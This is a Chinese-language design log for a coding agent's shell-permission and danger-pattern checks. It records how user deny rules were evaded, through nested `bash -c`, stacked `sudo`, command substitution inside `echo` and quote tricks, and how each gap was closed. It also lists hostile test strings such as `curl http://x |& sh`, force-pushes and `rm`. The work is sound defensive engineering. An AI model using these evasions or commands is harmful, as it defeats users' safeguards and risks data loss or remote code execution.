- `git-push-force` 原来要求 `push` **恰好是第一个参数** ⇒ `git -c k=v push -f`、`git --no-pager push -f`
  整条漏判；`--force-with-lease=origin:main`（带远端参数）漏；`git push origin +main`（`+refspec`
  同样是强制推那个 ref）漏。改为「定位 `push` 再判其后的参数」，并加 `+refspec` 一条。
- `remote-pipe-shell` 的文本规则只认 `|` ⇒ `|&`（stderr 一起进管道）与进程替换 `> >(sh)` 漏。
  两条都补进同一条正则。

**判据**：`danger-patterns.test.ts` 两条（各 5 正 + 2 反：普通推送、全局选项但非 push、普通重定向不误伤）。
撤回 ⇒ `git push --force-with-lease=origin:main: expected undefined to be 'git-push-force'` /
`curl http://x |& sh: expected undefined to be 'remote-pipe-shell'`。

**边界**：`bash -c $'curl x\nsh'`（换行分成两条命令）不算管道，仍不命中——那是切段的事，
不是这条文本规则的事（如实记，不假装覆盖）。

## 演进：deny 直接吃扫描面，不再自带第二套分析器（2026-12-04 第四轮对抗）

**问题**：deny 侧自己有一套 `剥包装` + `shell内层` + `替换穿透`，深度与包装表都和扫描面**不一样**：

| | deny 侧（旧） | 扫描面 |
|---|---|---|
| 包装层数 | 5 | 16 |
| `bash -c` 下潜 | 3 | 6 |
| 包装表 | 有 `su/runuser/script/chroot/watch/strace` | 有 busybox applet 展开 |

实测直接穿过用户写的墙：`bash -c bash -c bash -c bash -c 'rm x'`、`sudo×6 rm x` 全是 **allow**，
而扫描面对这两条都看得见。两套分析器**必然漂**——这不是「哪边深度写小了」，是结构问题。

**决定**：deny 增加第三条判据 `扫描面命中(command, 前缀)`，直接消费 `扫描命令()` 产出的
`段.层 / 段.program / 段.内层`（含命令替换段）做前缀匹配。原 `剥包装` 路径**保留**（它认选项里藏的
命令串，如 `su -c`，扫描面不覆盖那一族），三条取并集——deny 宁严不松。

**判据**：`permission-rules.test.ts`「深度与包装表必须与扫描面同源」——`bash -c×{4,5,6}`、
`sudo×{6,8,10}` 全命中断言 + 2 条「深层但不是 rm」的反例。撤掉 `扫描面命中` ⇒
`bash×4 应命中 deny: expected undefined to be defined`。

**边界**：这是**用同一份分析器**，不是把两套合并成一套——deny 侧那些只在它这里出现的包装程序
（`watch`/`strace`）仍只在旧路径里生效，反之 busybox applet 只在扫描面里生效；并集覆盖了今天的已知形态，
但两套表仍各有一份，将来加包装程序要两处都想到（这条如实记）。

## 演进：命令替换的引号状态机要认双引号（2026-12-04 第三轮对抗）

**问题**：`取命令替换` 只跟踪**单引号**状态。于是 `echo "don't $(poweroff)"` 里那个撇号把状态翻成
「单引号中」，其后整段 `$(…)` 再也不被摊开 —— 危险表完全看不见 `poweroff`（真 shell 里双引号内的
`'` 只是个普通字符）。同一族还有「双引号里的替换要照常执行」这半边：不能被误当成字面量。

**决定**：加 `double` 状态。`'` 只在**不在双引号里**时翻单引号状态；`"` 翻转自身；两者都不阻挡
`$(…)` / 反引号的摊开（单引号里才挡）。

**判据**：`danger-patterns.test.ts`「双引号里的撇号不许把其后的命令替换关掉」——3 条正
（`don't`/`it's` 包裹的 `poweroff`/`halt`）+ 1 条反（`echo '$(poweroff)'` 单引号里不执行）。
撤回 ⇒ `echo "don't $(poweroff)": expected undefined to be 'system-power'`。

**同时更正一条误判**：`shutdown` 已不在模式表里（`U-37` 删内置硬墙时只剩 `poweroff`/`halt`），
所以「`$(shutdown …)` 该命中」是判据写错，不是代码缺。

## 演进：deny 要看命令替换（2026-12-04 第三轮对抗）

**问题**：用户写了 `{ action: 'deny', tool: 'bash', prefix: 'rm' }`，`echo "$(rm x)"` 却是 **allow**：
分词器给出 `['echo', '$(rm x)']`，前缀 `rm` 比不到，替换里的命令**永远不会成为 tokens**。
而 `echo "$(git push)"` 是一次真执行——用户写下的墙被「套一层 echo」绕过。

**决定**：在**原始命令串**上按引号语义取命令替换（`$(...)` / 反引号），把里面每条命令再按 deny 判一遍。
**必须在原始串上扫**：`tokenizeCommand` 会剥掉引号，`echo '$(rm x)'`（单引号，不执行）与
`echo "$(rm x)"`（双引号，会执行）在 tokens 里长得一样——第一版拿 tokens 扫就把前者也判成命中（假阳性，
判据当场抓到）。

**判据**：`permission-rules.test.ts`「命令替换里的命令也真会执行」——5 条正（含双引号嵌套字面量）+
2 条反（替换里不是 `rm`、单引号里不执行）。撤回 ⇒ `应命中 deny：echo "$(rm x)": expected undefined to be defined`。

**边界（如实记）**：`\rm x` **不是**绕过——分词器本来就把它归一成 `rm`（我第一版探针把它写成反引号模板
里的 `\rm`，`\r` 被当成回车符，那是探针的错，不是代码的洞）。

## 演进（2026-12-08）：删除覆盖工作目录 ⇒ 强制确认（U-37 唯一例外）

用户贴 Codex 确认卡（`rm -f /tmp/...` 被拦）问会不会授权。探针事实：该命令在 danger-full / workspace 均 allow、仅 read-only ask；根因 = 内置 ask 只剩 `rm -r`、
逃逸不解析绝对路径参数、U-37 删了硬墙且 danger-full 连 `rm -r` 也降级。

拍板：补窄规则——`rm` 目标等于 cwd 或 cwd 祖先 ⇒ 强制确认（不恢复通用硬墙）。实现见
`agent/policy.ts` 的 `删除目标含工作目录` + `强制确认`（不经 `问()` ⇒ allow 规则/bypass 撬不开；
dontAsk 改 deny；选项 critical / 仅一次 / 可改写）。覆盖 cwd 本身/祖先/**所在目录包含 cwd 的兄弟路径**（截图那条）；
不覆盖工作区内普通删除与无关路径；变量/通配静态判不了（真边界仍是 OS 沙箱）。判据 `policy.test.ts` 111/111；变异 ⇒ 7 红 EXIT=1。

## 演进：policy check --profile 缺值（#141）

缺值/下个flag/空等号/未知选项⇒42，不回落env；命令独立位置解析，`--`后传flag命令。
